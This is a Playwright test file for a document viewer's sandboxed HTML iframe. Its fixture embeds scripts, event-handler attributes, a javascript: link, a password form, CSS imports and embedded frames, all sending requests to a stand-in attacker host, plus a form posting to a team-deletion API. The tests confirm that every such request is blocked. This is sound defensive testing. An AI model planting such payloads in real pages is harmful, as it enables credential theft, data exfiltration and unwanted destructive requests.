import { expect, type Page, test } from "@playwright/test";
import { listOf, type LocalWorld, newWorld, serveLocal } from "./support/local-server.ts";
import { signIn, stubNetwork } from "./support/network.ts";

// 文書ビューア（docs/nd-factory/detail/documents.md）の HTML の枠の隔離と、枠の中の移動と幅。版・検索・ソースの表示は test/documents-screen.test.tsx、承認からの行き来は test/documents-app.test.tsx が見る

type Row = Record<string, unknown>;
const PROJECT = "prj_01935b4e-7c2a-7d10-8f3e-00000000a011";
const COMMIT = "0123456789abcdef0123456789abcdef01234567";
const PATH = "docs/site/index.html";
const DOCS = `/p/${PROJECT}/docs?repo=acme/web`;

// スクリプト・フォーム・外の資源・親のページへの操作を仕込んだ HTML。どれも https://evil.example.com へ知らせようとする
const EVIL = "https://evil.example.com";
const HTML = `<!doctype html><html lang="ja"><head><title>構成</title>
<meta http-equiv="refresh" content="0;url=${EVIL}/refresh">
<base href="${EVIL}/base/">
<link rel="stylesheet" href="${EVIL}/style.css">
<style>h1 { color: rgb(1, 2, 3); } @import url("${EVIL}/import.css"); body { background: url("${EVIL}/bg.png"); }</style>
<script>parent.__reached = "script"; fetch("${EVIL}/script");</script>
</head><body onload="fetch('${EVIL}/onload')">
<h1 id="top">構成の題</h1>
<nav><a href="#last">終わりへ</a> <a href="other.html">ほかの文書</a> <a href="https://example.com/outer">外</a>
<a href="javascript:void(top.__reached = 'javascript')">罠</a></nav>
<img src="${EVIL}/image.png" onerror="parent.__reached = 'onerror'">
<iframe src="${EVIL}/frame"></iframe><object data="${EVIL}/object"></object><embed src="${EVIL}/embed">
<svg width="10" height="10" onload="parent.__reached = 'svg'"><script>parent.__reached = "svg-script"</script><image href="${EVIL}/svg.png" /></svg>
<form action="${EVIL}/form" method="post"><input name="password"><button>送る</button></form>
<form action="https://api.example.com/v1/teams/delete" method="post"><button>消す</button></form>
<table><tr>${"<td>幅の広い表の値</td>".repeat(30)}</tr></table>
${"<p>段落</p>".repeat(80)}
<h2 id="last">終わりの見出し</h2>
</body></html>`;

const entry = (path: string, title: string, over: Row = {}): Row => ({ kind: "document", depth: 0, title, path, format: path.endsWith(".html") ? "html" : "markdown", size: 100, listed: true, changed: false, ...over });

function worldOf(set: Row, body: Row): LocalWorld {
  const shared = { project_id: PROJECT, repository: "acme/web", commit: COMMIT };
  return newWorld({
    replies: {
      "repositories.list": listOf([{ repo_id: "repo_01935b4e-7c2a-7d10-8f3e-00000000a021", project_id: PROJECT, github_repo: "acme/web", primary: true, added_at: "2026-01-01T00:00:00.000Z", doc_branch: null, doc_paths: ["docs"] }]),
      "documents.list": listOf([{ ...shared, branch: "main", committed_at: "2026-01-02T03:04:05.000Z", pull_request: null, outline_errors: [], truncated: false, untitled: 0, ...set }]),
      "documents.get": { ok: true, item: { ...shared, ...body } },
    },
  });
}

async function open(page: Page, world: LocalWorld, path: string): Promise<void> {
  await stubNetwork(page, { loginReady: true, finishLogin: true });
  await serveLocal(page, world);
  await signIn(page, path);
}

// ネットワークまで届いた要求の URL。CSP が止めた要求は、ここまで来ない
async function outgoing(page: Page): Promise<string[]> {
  const urls: string[] = [];
  await page.route(/evil\.example\.com|teams\/delete/, (route) => {
    urls.push(route.request().url());
    return route.abort();
  });
  return urls;
}

const openHtml = async (page: Page) => {
  const world = worldOf({ documents: [entry(PATH, "構成"), entry("docs/site/other.html", "ほか")] }, { path: PATH, format: "html", text: HTML });
  await open(page, world, `${DOCS}&path=${PATH}`);
  const body = page.frameLocator("iframe.nd-docs-html");
  await expect(body.getByRole("heading", { name: "構成の題" })).toBeVisible();
  return { world, body };
};

const reached = (page: Page) => page.evaluate(() => (window as unknown as { __reached?: string }).__reached);

async function expectIsolated(page: Page): Promise<void> {
  const element = page.locator("iframe.nd-docs-html");
  expect(await element.getAttribute("sandbox")).not.toMatch(/allow-(scripts|same-origin|forms)/);
  const frame = await (await element.elementHandle())!.contentFrame();
  // 枠の中で、ブラウザーの外から試す。文書のスクリプトが動いたとしても届かないことを見る
  const open = await frame!.evaluate(() => {
    const tries: Record<string, () => unknown> = {
      cookie: () => document.cookie,
      localStorage: () => localStorage.length,
      sessionStorage: () => sessionStorage.length,
      parent: () => parent.document.title,
    };
    return Object.entries(tries).flatMap(([name, attempt]) => {
      try {
        attempt();
        return [name];
      } catch {
        return [];
      }
    });
  });
  expect(open).toEqual([]);
  expect(await frame!.evaluate(() => fetch("https://api.example.com/v1/projects/list", { method: "POST", body: "[]" }).then(() => "reached", () => "blocked"))).toBe("blocked");
}

test("HTML を見た目のまま描き、仕込んだスクリプト・フォーム・外の資源は、どれも動かず届かない。枠はフロントと別の origin で、Cookie・ストレージ・API・フロントの DOM に届かない", async ({ page }) => {
  await page.emulateMedia({ colorScheme: "dark" });
  const { body } = await openHtml(page);
  // 暗い配色でも、背景を書かない HTML は白の上に描く
  await expect(page.locator("iframe.nd-docs-html")).toHaveCSS("background-color", "rgb(255, 255, 255)");
  // ページの差し替えより先に当たるよう、後から足して開き直す
  const urls = await outgoing(page);
  await page.reload();
  await expect(body.getByRole("heading", { name: "構成の題" })).toHaveCSS("color", "rgb(1, 2, 3)");
  await body.getByRole("button", { name: "送る" }).click();
  await body.getByRole("button", { name: "消す" }).click();
  await body.getByText("罠").click();
  // 枠の中を動かした後も、枠は文書のまま、フロントも元のまま
  await expect(body.getByRole("heading", { name: "構成の題" })).toBeAttached();
  await expect(page).toHaveURL(/\/docs\?/);
  expect(await reached(page)).toBeUndefined();
  await expectIsolated(page);
  // 仕込んだ送り先（外と API）はどれも urls が見る。フロントも自分で API を呼ぶので、呼び出しの件数では比べない
  expect(urls).toEqual([]);
});

test("HTML が読める幅で横にはみ出さずに出る。中の目次は枠の中で送り、ほかの文書はページで開き、外のリンクは新しいタブで開く", async ({ page }) => {
  await page.context().route("https://example.com/**", (route) => route.fulfill({ body: "外" }));
  const { body } = await openHtml(page);
  const box = (await page.locator("iframe.nd-docs-html").boundingBox())!;
  expect(box.width).toBeGreaterThanOrEqual(880);
  expect(box.height).toBeGreaterThanOrEqual(380);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await body.getByRole("link", { name: "終わりへ" }).click();
  await page.locator("iframe.nd-docs-html").evaluate((element) => element.scrollIntoView({ block: "end" }));
  await expect(body.getByRole("heading", { name: "終わりの見出し" })).toBeInViewport();
  const popup = page.waitForEvent("popup");
  await body.getByRole("link", { name: "外" }).click();
  expect((await popup).url()).toBe("https://example.com/outer");
  await body.getByRole("link", { name: "ほかの文書" }).click();
  await expect(page).toHaveURL(new RegExp(`path=${encodeURIComponent("docs/site/other.html")}`));
});
